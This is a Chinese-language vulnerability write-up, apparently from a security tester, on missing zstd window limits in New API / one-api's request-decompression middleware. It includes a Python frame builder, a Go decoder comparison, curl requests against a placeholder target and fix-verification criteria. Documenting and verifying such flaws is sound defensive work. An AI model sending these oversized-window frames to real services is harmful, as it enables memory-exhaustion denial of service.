# New API / one-api：zstd 请求体解压未限制 window（DoS 面）

> 归类说明：本条目属于资源耗尽/DoS 面，最贴「protocol」（帧格式/协议解析层未做上限校验）。
> 关键词：zstd、Content-Encoding、DecompressRequestMiddleware、WithDecoderMaxWindow、f3660175。

## 1. 原理与修复边界

New API 的 `middleware.DecompressRequestMiddleware` 在 `Content-Encoding: zstd` 分支里调用无参
`zstd.NewReader(r)`，没有传 `zstd.WithDecoderMaxWindow(...)`。

klauspost/compress 解码器在**产生任何解压输出之前**就按帧头 `Window_Descriptor` 声明的 window 大小
预分配缓冲（v1.18.3：`framedec.go:257-267`、`decoder.go:726-736`）。因此：

- 一个 71 字节的合法 zstd 帧，只要帧头声明 16MiB window，服务端就要先吃 16MiB；
- 声明值不设上限，攻击者可线性（甚至更高）放大，且并发即倍数放大；
- 帧内载荷只需是合法 JSON，就能走完整条「解压 → json 解码 → 路由」链路。

上游用 commit **f3660175** 加固：`zstd.NewReader(r, zstd.WithDecoderMaxWindow(8<<20), ...)`。
部署版若未回补，则 8MiB 以上的 window 声明会被照单接受。

## 2. 前置条件

1. 目标是 New API / one-api，且 `/v1/chat/completions` 等路由挂了 `DecompressRequestMiddleware`。
   判栈：`GET /api/status` 看 `x-new-api-version`；`GET /` 看前端；速率限制/注册开关另判。
2. 任意已注册用户的 `sk-` 令牌即可（实测 quota=0 的自建令牌也能触达解压与 distributor）。
3. 请求头必须齐全：`Content-Encoding: zstd`、`Content-Type: application/json`、`Origin: <前端域>`。
4. 解压后的载荷必须是**合法 JSON**（否则错误点前移到 json 解码，判据失真）。
5. 本机直连：必须 `--noproxy '*'`，否则拿到的是代理页（经典假阴性）。

## 3. 构造声明大 window 的合法 zstd 帧

### 3.1 帧头字段速查

| 字节 | 含义 |
|---|---|
| `28 b5 2f fd` | zstd magic |
| `00` | Frame_Header_Descriptor：`Single_Segment=0`，无 checksum / 无 dict |
| `0x70` | Window_Descriptor：`WindowLog = 10 + Exponent`，`Exponent = 0x70>>3 = 14` ⇒ windowLog=24 ⇒ 16MiB；`Mantissa = 0x70&7 = 0` |
| `f1 01 00` | Block_Header（3 字节小端） = `(len<<3) | (type<<1) | last` ⇒ 62 字节 raw 块、last=1 |
| payload | 62 字节 JSON |

要点：**window 大小由 WD 决定只在 `Single_Segment=0` 时成立**；`Single_Segment=1` 的帧 window 由
Frame_Content_Size 推得，改 WD 无效。这就是为什么必须显式把 FHD 写成 `0x00`。

### 3.2 脚本 build_zstd_frame.py

```python
#!/usr/bin/env python3
# 生成「声明指定 window 的合法 zstd 帧」。默认 16MiB（windowLog=24）。
import sys, json

MAGIC = b"\x28\xb5\x2f\xfd"

def build_frame(payload: bytes, window_log: int = 24) -> bytes:
    assert 10 <= window_log <= 41
    fhd = 0x00                      # Single_Segment=0 -> window 由 WD 决定
    exponent = window_log - 10      # 16MiB -> 14
    mantissa = 0
    wd = (exponent << 3) | mantissa # 16MiB -> 0x70
    n = len(payload)
    assert n < (1 << 21)
    bh = ((n << 3) | (0 << 1) | 1).to_bytes(3, "little")  # raw block, last=1
    return MAGIC + bytes([fhd, wd]) + bh + payload

if __name__ == "__main__":
    payload = json.dumps(
        {"model": "gpt-4o", "messages": [{"role": "user", "content": "hi"}]},
        separators=(",", ":"),
    ).encode()
    wl = int(sys.argv[1]) if len(sys.argv) > 1 else 24
    frame = build_frame(payload, wl)
    sys.stdout.buffer.write(frame)   # > frameB_chat.zst
    sys.stderr.write("payload=%dB frame=%dB windowLog=%d hex=%s\n"
                     % (len(payload), len(frame), wl, frame[:9].hex()))
```

自检（帧合法性与 window 声明）：

```bash
python3 build_zstd_frame.py 24 > frameB_chat.zst
xxd frameB_chat.zst | head -1        # 28b5 2ffd 0070 f101 007b ...  (前 9 字节即帧头)
zstd -l -v frameB_chat.zst           # Window Size: 16384.00 KB (16777216 B)
```

对照组 frameA：同样脚本但用 `window_log=10`（或直接用 `zstd -1` 正常压缩），它是**小 window**，
用来证明「该路由本来就会解压并进入 distributor」。
本次实测 frameA 首字节为 `28b52ffd 20 3e f101`（Single_Segment=1），frameB 为 `28b52ffd 00 70 f101`。

## 4. 本地双解码对照（必做，用于排除「帧构造无效」）

目的：同一帧在「rc.41 等价无参解码器」上能解、在「HEAD 修复配置」上被拒。
只有这一步成立，线上差异才能归因到版本未回补，而不是帧本身不合法。

```go
// godec/zstest/main.go  （go.mod: require github.com/klauspost/compress v1.18.3）
package main

import (
	"bytes"
	"fmt"
	"os"

	"github.com/klauspost/compress/zstd"
)

func decode(b []byte, strict bool) (string, error) {
	var (
		d   *zstd.Decoder
		err error
	)
	if strict { // 模拟上游 f3660175 之后的配置
		d, err = zstd.NewReader(bytes.NewReader(b),
			zstd.WithDecoderMaxWindow(8<<20),
			zstd.WithDecoderMaxMemory(32<<20),
			zstd.WithDecoderConcurrency(1))
	} else { // 模拟 rc.41 的无参调用
		d, err = zstd.NewReader(bytes.NewReader(b))
	}
	if err != nil {
		return "", err
	}
	defer d.Close()
	out, err := d.DecodeAll(b, nil) // DecodeAll 更直接在帧头阶段判定 window
	return string(out), err
}

func main() {
	for _, f := range os.Args[1:] {
		b, _ := os.ReadFile(f)
		o1, e1 := decode(b, false)
		o2, e2 := decode(b, true)
		fmt.Printf("== %s (%dB first=%x)\n", f, len(b), b[:9])
		fmt.Printf("  default NewReader        : ok=%v out=%q err=%v\n", e1 == nil, o1, e1)
		fmt.Printf("  WithDecoderMaxWindow(8M) : ok=%v out=%q err=%v\n", e2 == nil, o2, e2)
	}
}
```

期望输出（本次实测）：

```
== frameA_chat.zst (71B first=28b52ffd203ef101)
  default NewReader        : ok=true  out="{\"model\":\"gpt-4o\",...}" err=<nil>
  WithDecoderMaxWindow(8M) : ok=true  out="{\"model\":\"gpt-4o\",...}" err=<nil>
== frameB_chat.zst (71B first=28b52ffd0070f101)
  default NewReader        : ok=true  out="{\"model\":\"gpt-4o\",...}" err=<nil>
  WithDecoderMaxWindow(8M) : ok=false out="" err=window size exceeded
```

第二道旁证（不写 Go 也能做）：

```bash
zstd -d --memory=8MB -c frameB_chat.zst >/dev/null
# => "Window size larger than maximum : 16777216 > 8388608"
```

## 5. 线上正/负对照

A（正向对照，小 window）：

```bash
curl -sS --http1.1 --noproxy '*' -m 45 -D r3.hdr -o r3.body \
  -X POST 'https://<TARGET>/v1/chat/completions' \
  -H 'Origin: https://<前端域>' \
  -H 'Authorization: Bearer sk-<自建令牌>' \
  -H 'Content-Type: application/json' \
  -H 'Content-Encoding: zstd' \
  --data-binary @frameA_chat.zst
```

B（测试帧，16MiB window，**只有帧不同**）：

```bash
curl -sS --http1.1 --noproxy '*' -m 45 -D r4.hdr -o r4.body \
  -X POST 'https://<TARGET>/v1/chat/completions' \
  -H 'Origin: https://<前端域>' \
  -H 'Authorization: Bearer sk-<自建令牌>' \
  -H 'Content-Type: application/json' \
  -H 'Content-Encoding: zstd' \
  --data-binary @frameB_chat.zst
```

本次实测回显（两次间隔 ~9s，同一 sk- 令牌）：

```
A: HTTP/1.1 503 Service Unavailable
   {"error":{"code":"model_not_found","message":"No available channel for model gpt-4o under group default (distributor) (request id: ...)","type":"new_api_error"}}
B: HTTP/1.1 503 Service Unavailable
   {"error":{"code":"model_not_found","message":"No available channel for model gpt-4o under group default (distributor) (request id: ...)","type":"new_api_error"}}
```

`diff r3.body r4.body` 除 request id 外**逐字一致**。

## 6. 判据

| 观察 | 结论 |
|---|---|
| A、B 返回**同一业务错误**（model_not_found / 信道相关 / 配额相关） | 两帧都被成功解压并进入后续管线 ⇒ **window 上限缺失，成立** |
| B 返回 400 / 413 / `window size exceeded` / `invalid input: ...` | 已回补 `WithDecoderMaxWindow` 或网关层拦下 ⇒ 不成立 |
| B 返回 `invalid character ...` 之类 JSON 解析错误 | 解压成功但载荷不是合法 JSON ⇒ **判据无效**，换回合法 JSON 重做 |
| 两帧都返回 401/403 鉴权错误 | 令牌或 Origin 有问题，没到解压层 ⇒ 换令牌重做 |

注意 request id 不同不构成差异：它是每次请求生成的，body 其余字段一致即可对比。

## 7. 常用失败原因（踩过的坑）

1. **走本机代理**：返回代理页/502，结论全错。所有命令加 `--noproxy '*'`。
2. **payload 不是合法 JSON**：解压通过后死在 json 解码，看起来像「被拒」。这是最常见的误判。
3. **漏了 `Content-Encoding: zstd`**：中间件不进入，二进制被当 JSON 解析 → 400。
4. **拿未挂中间件的路由做对照**：如 `/api/user/login` 会返回 `200 {"message":"Invalid parameters"}`
   （rc.41 的 router 注册顺序导致该路由没有解压中间件），它不是解压错误，不能当阴性证据。
5. **用 Single_Segment=1 却改 WD**：window 由 Frame_Content_Size 决定，改 WD 无效；必须 FHD=0x00。
6. **缺 `Origin` 头**：可能被 CORS/中间件提前挡掉。
7. **先用不存在的 model**：这是刻意的——只有「路由/模型分发」层的错误才能证明解压已走完；
   想更靠近源头可以用不存在的路径做反证，但别把 404 当作解压成功。

## 8. 利用面与定级

- 解码器在产生任何输出前就按帧头声明分配 window 缓冲，单请求即可让进程先吃下声明大小的内存；
- 声明值无上限 ⇒ 可放大到数十/数百 MiB，叠加并发即成可用性风险；
- 触达门槛极低：任意已注册用户自建 sk- 令牌（quota=0 亦可），无需管理员权限；
- 本次严格约束为只声明 16MiB，未做 ≥64MiB window、未做高解压比（zip-bomb 式）验证，
  故定级 **medium**；若目标按默认并发承接流量，实际影响可上调。

## 9. 修复验证 / 回归

修复后应满足：同一 `frameB_chat.zst` 返回 400/413 且错误信息含 window 相关字样；
`frameA_chat.zst` 仍 503 model_not_found（证明中间件本身仍正常工作，不是被整体摘掉）。
建议回归同时抓一次响应头与 body，避免把 WAF 拦截误判成修复。
